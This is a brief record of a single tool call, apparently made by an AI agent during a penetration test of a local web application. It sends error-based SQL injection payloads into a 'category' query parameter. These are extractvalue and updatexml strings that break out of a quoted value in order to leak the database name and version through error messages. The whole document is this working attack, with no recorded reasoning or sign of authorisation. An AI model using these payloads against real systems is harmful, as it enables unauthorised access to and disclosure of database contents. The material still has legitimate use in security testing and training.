# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"keyword":"Error in query","max-requests":3,"query":{"category":"Nature' AND {{params(p)}}-- -"},"timeout":15,"url":"http://127.0.0.1:32949/index.php","variables":{"p":["extractvalue(1,concat(0x7e,database()))","updatexml(1,concat(0x7e,database()),1)","extractvalue(1,concat(0x7e,version()))"]}},"identifier":"error_based_extract_db"}
```

